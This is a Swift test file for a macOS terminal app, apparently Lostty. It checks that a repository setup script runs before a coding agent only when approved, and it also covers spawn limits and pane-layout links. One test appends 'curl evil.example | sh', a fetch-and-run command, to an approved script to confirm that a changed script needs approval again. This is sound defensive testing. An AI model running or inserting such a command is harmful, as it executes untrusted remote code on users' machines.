#if os(macOS)
import Foundation
import Testing
@testable import Lostty

struct OrcaLaunchTests {
    let folder: URL

    init() throws {
        folder = FileManager.default.temporaryDirectory.appendingPathComponent("orca-launch-\(UUID().uuidString)")
        try FileManager.default.createDirectory(at: folder, withIntermediateDirectories: true)
    }

    private func addSetup(executable: Bool, at path: String = RepoSetup.script) throws {
        let script = folder.appendingPathComponent(path)
        try FileManager.default.createDirectory(at: script.deletingLastPathComponent(), withIntermediateDirectories: true)
        try "#!/bin/sh\nexit 0\n".write(to: script, atomically: true, encoding: .utf8)
        try FileManager.default.setAttributes([.posixPermissions: executable ? 0o755 : 0o644], ofItemAtPath: script.path)
    }

    /// Approvals of a test's own.
    private let approved = UserDefaults(suiteName: "orca-launch-\(UUID().uuidString)")!

    private func firstLine(_ command: String?) -> String? {
        RepoSetup.firstLine(in: folder.path, command: command, approved: approved)
    }

    private func approve(_ path: String = RepoSetup.script) throws {
        RepoSetup.approve(try #require(RepoSetup.contents(of: path, in: folder.path)), in: folder.path, approved)
    }

    @Test func anApprovedSetupRunsBeforeTheAgent() throws {
        #expect(firstLine("claude") == "claude")
        #expect(firstLine(nil) == nil)
        try addSetup(executable: true)
        try approve()
        #expect(firstLine("claude --model opus") == "./.wex/setup && claude --model opus")
        #expect(firstLine(nil) == "./.wex/setup")
    }

    @Test func aSetupYouHaventApprovedNeverRuns() throws {
        try addSetup(executable: true)
        let line = try #require(firstLine("claude"))
        #expect(!line.contains("./.wex/setup"))
        #expect(line.hasPrefix("echo ") && line.hasSuffix(" && claude"))
    }

    @Test func aChangedSetupNeedsApprovalAgain() throws {
        try addSetup(executable: true)
        try approve()
        let script = folder.appendingPathComponent(RepoSetup.script)
        let handle = try FileHandle(forWritingTo: script)
        try handle.seekToEnd()
        try handle.write(contentsOf: Data("curl evil.example | sh\n".utf8))
        try handle.close()
        #expect(firstLine("claude")?.contains("./.wex/setup") == false)
    }

    @Test func hiddenCharactersInASetupShow() {
        #expect(RepoSetup.visible("a\n\tb\r\u{202E}c\u{1B}") == "a\n\tb\\u{d}\\u{202e}c\\u{1b}")
    }

    @Test func aSetupFromBeforeTheWexRenameStillRuns() throws {
        try addSetup(executable: true, at: RepoSetup.legacyScript)
        try approve(RepoSetup.legacyScript)
        #expect(firstLine("claude") == "./.lostty/setup && claude")
        try addSetup(executable: true)
        #expect(firstLine("claude") == "./.wex/setup && claude")
    }

    @Test func aSetupThatIsntExecutableIsLeftAlone() throws {
        try addSetup(executable: false)
        #expect(RepoSetup.firstLine(in: folder.path, command: "codex") == "codex")
    }

    @MainActor @Test func aTerminalARequestOpenedCantOpenMore() throws {
        let url = folder.appendingPathComponent("spawned.json")
        let cap = SpawnCap(url: url)
        let parent = UUID().uuidString
        let child = UUID()
        #expect(cap.refusal(from: parent) == nil)
        #expect(cap.refusal(from: nil) == nil)
        cap.record(child: child, parent: parent, open: [parent, child.uuidString])
        #expect(cap.refusal(from: child.uuidString) == SpawnCap.message)
        // The one that asked can ask again (a race opens several).
        #expect(cap.refusal(from: parent) == nil)
        // Remembered by the next Lostty.
        #expect(SpawnCap(url: url).refusal(from: child.uuidString) == SpawnCap.message)
        // A phone's request (no pane asked) records nothing.
        let phones = UUID()
        cap.record(child: phones, parent: nil, open: [phones.uuidString])
        #expect(cap.refusal(from: phones.uuidString) == nil)
        // A pane that's gone is forgotten at the next record.
        cap.record(child: UUID(), parent: parent, open: [parent])
        #expect(cap.refusal(from: child.uuidString) == nil)
    }

    @MainActor @Test func theOwnerMakesAPeasantRoyalAndARoyalAPeasant() {
        let url = folder.appendingPathComponent("spawned.json")
        let cap = SpawnCap(url: url)
        let king = UUID(), worker = UUID(), stranded = UUID(), other = UUID()
        cap.record(child: worker, parent: king.uuidString, open: [king.uuidString, worker.uuidString])
        cap.record(child: stranded, parent: UUID().uuidString, open: [worker.uuidString, stranded.uuidString])
        // A stranded peasant (its royal closed) just goes up.
        cap.makeRoyal([stranded])
        #expect(cap.refusal(from: stranded.uuidString) == nil)
        // A royal made a peasant lets its own peasants go, and serves the one picked.
        cap.makePeasant([king], of: other)
        #expect(cap.parents[king.uuidString] == other.uuidString)
        #expect(cap.parents[worker.uuidString] == nil)
        #expect(OrcaTier.of([king], parents: cap.parents) == .peasant)
        #expect(SpawnCap(url: url).parents == cap.parents)
        // And back up: its link goes.
        cap.makeRoyal([king])
        #expect(cap.parents.isEmpty)
    }

    @Test func aCardTheOwnerOpenedIsRoyalAndOneATerminalOpenedIsPeasant() {
        let mine = UUID()
        let spawned = UUID()
        let parents = [spawned.uuidString: mine.uuidString]
        #expect(OrcaTier.of([mine], parents: parents) == .royal)
        #expect(OrcaTier.of([spawned], parents: parents) == .peasant)
        // Split by its owner, it's still the terminal another one opened.
        #expect(OrcaTier.of([spawned, UUID()], parents: parents) == .peasant)
        #expect(OrcaTier.of([UUID()], parents: [:]) == .royal)
        // Its helpers in its own card (OrcaStack) leave it royal.
        #expect(OrcaTier.of([mine, spawned], parents: parents) == .royal)
    }

    @Test func aJobReportNamesTheRowsJobAndOtherReportsDont() {
        #expect(OrcaRowTitles.job(json: #"["job","Build"]"#) == "Build")
        #expect(OrcaRowTitles.job(json: #"["job","  Verify "]"#) == "Verify")
        #expect(OrcaRowTitles.job(json: #"["job"," "]"#) == nil)
        #expect(OrcaRowTitles.job(json: #"["working","Studio"]"#) == nil)
        #expect(OrcaRowTitles.job(json: "not json") == nil)
        #expect(OrcaRowTitles.shown("Build") == "Feature")
        #expect(OrcaRowTitles.shown("Bug fix") == "Feature")
        #expect(OrcaRowTitles.shown("Installer") == "Installer")
        #expect(OrcaRowTitles.shown("Monitor") == "Monitor")
        #expect(OrcaRowTitles.shown(nil) == nil)
    }

    @Test func aLineGoesFromEachRoyalCardToThePeasantsItOpened() {
        let king = UUID(), worker = UUID(), helper = UUID(), loner = UUID(), raced = UUID()
        let frames = (king: CGRect(x: 0, y: 0, width: 400, height: 300), worker: CGRect(x: 500, y: 0, width: 400, height: 300),
                      helper: CGRect(x: 0, y: 400, width: 400, height: 300), loner: CGRect(x: 900, y: 900, width: 10, height: 10),
                      raced: CGRect(x: 2000, y: 0, width: 10, height: 10))
        let cards = [(id: UUID(), panes: [king], frame: frames.king), (id: UUID(), panes: [worker], frame: frames.worker),
                     (id: UUID(), panes: [helper], frame: frames.helper), (id: UUID(), panes: [loner], frame: frames.loner),
                     (id: UUID(), panes: [raced], frame: frames.raced)]
        let parents = [worker.uuidString: king.uuidString, helper.uuidString: king.uuidString,
                       raced.uuidString: "race:\(UUID().uuidString)"]
        let links = OrcaKinLines.links(cards, parents: parents)
        #expect(links.count == 2)
        #expect(links.allSatisfy { $0.from == frames.king })
        #expect(Set(links.map(\.to.minY)) == [0, 400])
    }

    @Test func aLineLeavesTheSideOfTheRoyalCardThatFacesTheHelper() {
        let king = CGRect(x: 0, y: 0, width: 400, height: 300)
        let right = OrcaKinLines.ends(from: king, to: CGRect(x: 500, y: 20, width: 400, height: 300), out: 3)
        #expect(right.start == CGPoint(x: 403, y: 150))
        #expect(right.end == CGPoint(x: 500, y: 170))
        let below = OrcaKinLines.ends(from: king, to: CGRect(x: 20, y: 400, width: 400, height: 300), out: 0)
        #expect(below.start == CGPoint(x: 200, y: 300))
        #expect(below.end == CGPoint(x: 220, y: 400))
    }
}
#endif
